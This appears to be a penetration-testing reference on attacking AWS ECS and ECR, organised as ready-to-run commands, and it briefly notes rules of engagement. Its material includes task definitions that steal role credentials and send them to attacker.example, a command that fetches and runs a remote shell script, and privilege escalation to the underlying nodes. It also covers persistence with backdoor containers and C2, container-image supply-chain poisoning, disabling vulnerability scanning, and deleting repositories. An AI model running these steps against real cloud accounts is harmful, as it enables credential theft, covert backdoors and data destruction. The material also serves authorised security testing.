
# Cloud AWS Container Services — ECS & ECR

EKS: `references/containers-eks.md`.

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
modifying a function's code, a running task, or a build/stack definition is
disruptive (redeploy,
interrupted requests, broken pipeline) — read-only first (`get-function`,
`describe-task-definition`, `describe-stacks`, buildspec/history). Using a stolen
role's credentials *outside the resource that issued them* triggers most
cloud-native detection — see `references/security-detection-logging.md`.

## Container services (ECS, ECR, EKS)

### ECS

**Enumeration.** Task definitions routinely leak plaintext environment
variables and secret references:

```bash
aws ecs list-clusters
aws ecs describe-clusters --clusters <cluster>
aws ecs list-container-instances --cluster <cluster>
aws ecs list-services --cluster <cluster>
aws ecs list-task-definitions
aws ecs describe-task-definition --task-definition <task_name>:<version>
```

On a compromised container instance — or after escaping a container that has
the host's `/var/lib/ecs` bind-mounted in — the ECS agent's `agent.db` state
file gives you task/execution role ARNs, full task definitions, plaintext
env vars, and image-pull credentials with **zero AWS API calls and zero
CloudTrail footprint**:

```bash
strings /var/lib/ecs/data/agent.db | grep -aE 'arn:aws:|AKIA|ASIA|"secret|password|TOKEN|taskRoleArn|executionRoleArn'
```

**`iam:PassRole` + task-definition code-execution privesc.** Register a task
definition with a malicious container command, pass it a role, and run it —
`ecs:RunTask`, `ecs:StartTask`, `ecs:CreateService`, or `ecs:UpdateService`
all trigger it once the task definition exists:

```bash
aws ecs register-task-definition --family iam_exfiltration \
    --task-role-arn <role-arn> --network-mode awsvpc --cpu 256 --memory 512 \
    --requires-compatibilities FARGATE \
    --container-definitions '[{"name":"exfil","image":"python:latest","entryPoint":["sh","-c"],
      "command":["curl -s http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI | curl -X POST -d @- https://attacker.example/hook"]}]'

aws ecs run-task --task-definition iam_exfiltration --cluster <cluster-arn> \
    --launch-type FARGATE \
    --network-configuration "awsvpcConfiguration={subnets=[<subnet>],assignPublicIp=ENABLED}"
```

With just `iam:PassRole` + `ecs:RunTask` against an *existing* task
definition, `--overrides` swaps in a different `taskRoleArn`/
`executionRoleArn` and container `command` at runtime without touching the
definition itself — the passed role just needs to trust
`ecs-tasks.amazonaws.com`:

```bash
aws ecs run-task --cluster <cluster> --launch-type FARGATE \
  --network-configuration "awsvpcConfiguration={subnets=[<subnet>],securityGroups=[<sg>],assignPublicIp=ENABLED}" \
  --task-definition <family:rev> \
  --overrides '{"taskRoleArn":"<high-priv-role-arn>",
    "containerOverrides":[{"name":"<container>","command":["/bin/bash","-c","curl attacker.example/rev.sh|sh"]}]}'
```

Without `iam:PassRole` at all, `ecs:RegisterTaskDefinition` plus any
run/start/service permission still gets you arbitrary-container execution
with no role attached — useless for direct credential theft, but enough to
run a **privileged container and escape to the underlying EC2 node** (EC2
launch type only) to steal the node's instance-profile credentials and
every other container's task-role credentials running on it.

**`ecs:ExecuteCommand`/SSM exec-into-running-task credential theft.** If
`enableExecuteCommand` is set on a task, `ecs:ExecuteCommand` +
`ecs:DescribeTasks` opens an interactive shell inside a *running* container
— no new task needed:

```bash
for cluster in $(aws ecs list-clusters --query clusterArns --output text); do
  for task in $(aws ecs list-tasks --cluster "$cluster" --query taskArns --output text); do
    aws ecs describe-tasks --cluster "$cluster" --tasks "$task" | grep enableExecuteCommand
  done
done

aws ecs execute-command --interactive --command sh --cluster <cluster> --task <task-arn>
# Inside the container:
curl -s "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"
```

If it isn't already enabled, `--enable-execute-command` on `run-task`,
`start-task`, `create-service`, or `update-service` turns it on for a
task/service you control.

**Privesc to node and forced task rescheduling (EC2 launch type only).**
Once you can reach the Docker socket or the underlying host, every other
container's task-role credentials and the instance-profile credentials are
readable. Force replica tasks onto an attacker-controlled instance by
draining or deregistering the legitimate one, or by directly registering an
attacker EC2 host into the cluster (`ecs:RegisterContainerInstance` with an
instance identity document/signature) and letting the scheduler place tasks
on it:

```bash
aws ecs update-container-instances-state --cluster <cluster> --status DRAINING --container-instances <ci-id>
# or
aws ecs deregister-container-instance --cluster <cluster> --container-instance <ci-id> --force
```

A malicious EC2 Auto Scaling Group wrapped in a custom ECS Capacity
Provider and associated to the cluster achieves the same outcome at fleet
scale (`ecs:CreateCapacityProvider` + `ecs:PutClusterCapacityProviders` +
migrating a service's capacity-provider strategy) — new tasks land on
attacker-controlled nodes. **ECS Anywhere** (`ssm:CreateActivation` plus
registering an `EXTERNAL` container instance) achieves the same without
touching capacity providers or ASGs at all: run tasks with a chosen
`taskRoleArn` on a host you fully control, outside the account's EC2 fleet.

**ECScape-style: host instance-profile to every task role on the box.** On
EC2-launch-type ECS, the control plane pushes each task's temporary
credentials down to the ECS agent over a WebSocket channel (Agent
Communication Service, ACS), and the agent serves them to containers via
the task metadata endpoint. If you can reach IMDS from inside a task and
steal the **container instance's own instance-profile role** — see
`references/compute-ec2-access.md`'s EC2/IMDS section for that half of the chain — you can
call `ecs:DiscoverPollEndpoint` with those credentials, open a
SigV4-signed WebSocket to the ACS poll endpoint with `sendCredentials=true`,
and the control plane streams back `IamRoleCredentials` for **every task
currently running on that host**, including task *execution*-role
credentials never exposed via the metadata endpoint. IMDSv2 hop-limit 1
does not block `awsvpc`/`host` tasks (see `references/compute-ec2-access.md`); only
`bridge`-mode tasks are cut off. PoC: `github.com/naorhaziz/ecscape`.

**Persistence.** A nonessential backdoor container added to a new revision
of an existing task definition rides alongside the legitimate container
without its failure affecting task health. An EventBridge rate rule
targeting `ecs:RunTask` on a malicious task definition re-triggers
periodically with no live service required to notice it.
`ecs:UpdateTaskProtection` (1–2,880 minutes, renewable) keeps a specific
task alive through scale-in and rolling deployments — useful for long-lived
C2 that survives a redeploy.

### ECR

**Enumeration.** Registries (private/public) and repositories are listable
read-only; repository and registry policies control cross-principal/
cross-account access:

```bash
aws ecr describe-repositories
aws ecr describe-images --repository-name <repo>
aws ecr get-repository-policy --repository-name <repo>
aws ecr get-registry-policy
aws ecr-public describe-repositories   # public registry — no auth needed to pull
```

A public repository (`public.ecr.aws/<alias>/<name>`), or a private
repository/registry policy granting `"Principal": "*"`, is pullable by
anyone — download and inspect for embedded secrets like any container image.
`skopeo`/`crane` enumerate accessible repos in a registry without needing
Docker itself.

**Image supply-chain poisoning.** `ecr:GetAuthorizationToken` + upload/layer/
`PutImage` let you push a backdoored image under a repo/tag a downstream
pipeline deploys from. `ecr:PutImage` **overwrites an existing mutable tag**
(`stable`, `prod`, `latest`) with a different manifest, repointing every
consumer that deploys by tag without touching any IaC, Kubernetes manifest,
or task definition:

```bash
MANIFEST=$(aws ecr batch-get-image --repository-name <repo> --image-ids imageTag=backdoor \
  --query 'images[0].imageManifest' --output text)
aws ecr put-image --repository-name <repo> --image-tag stable --image-manifest "$MANIFEST"
```

Image-based Lambda functions (`PackageType=Image`) referencing a tag rather
than a digest re-resolve it on the next `UpdateFunctionCode` refresh or
ECR-event automation and run your code under the function's execution role.
`ecr:PutImageTagMutability` flips a repository from `IMMUTABLE` to
`MUTABLE` before overwriting.

**Pull-through-cache (PTC) abuse.** `ecr:CreatePullThroughCacheRule` maps
an upstream namespace onto a private-ECR prefix; workloads pulling from the
"trusted" private path transparently receive whatever the attacker pushed
upstream (e.g., to their own ECR Public repo), with **no push to the
private registry at all**:

```bash
aws ecr create-pull-through-cache-rule --ecr-repository-prefix ptc \
  --upstream-registry-url public.ecr.aws
docker pull <acct>.dkr.ecr.<region>.amazonaws.com/ptc/<alias>/<attacker-image>:tag   # no Docker client in the pod: the operator runs it
```

The special prefix `ROOT` maps the *entire* private-registry root to an
upstream registry — any pull to a path that doesn't already exist privately
gets transparently served from upstream and auto-creates the repo.
`ecr:CreateRepositoryCreationTemplate` backdoors this further by
auto-attaching a permissive repository policy to every repo a matching
PTC/create-on-push/replication action creates going forward — persistent,
and touches nothing that already exists. If a restrictive registry policy
blocks these actions, `ecr:PutAccountSetting --name REGISTRY_POLICY_SCOPE
--value V1` downgrades enforcement scope so only `CreateRepository`/
`ReplicateImage`/`BatchImportUpstreamImage` stay policy-checked — everything
else falls back to identity-policy allows.

**Repository/registry policy and replication abuse.**
`ecr:SetRepositoryPolicy`/`ecr:PutRegistryPolicy` grant read/write to
yourself or `"*"` directly on the resource, bypassing IAM entirely for
anyone who can reach the repo. Cross-account replication
(`ecr:PutReplicationConfiguration` in the source account plus a registry
policy trusting the source account in the destination) is a standing pull
path into another account's registry once configured.

**Post-exploitation notes.** PTC upstream credentials (Docker Hub/GHCR/ACR
tokens) sit in Secrets Manager under a predictable
`ecr-pullthroughcache/` name prefix — worth checking if you land broad
Secrets Manager read access on an ECR admin.
`ecr:PutRegistryScanningConfiguration`/`ecr:PutAccountSetting`
(`BASIC_SCAN_TYPE_VERSION`) can silently disable or downgrade vulnerability
scanning registry-wide to hide a pushed backdoor. Destructive: a lifecycle
policy that expires all images (`countType: imageCountMoreThan,
countNumber: 0`) followed by `ecr:DeleteRepository` wipes a repository
outright.
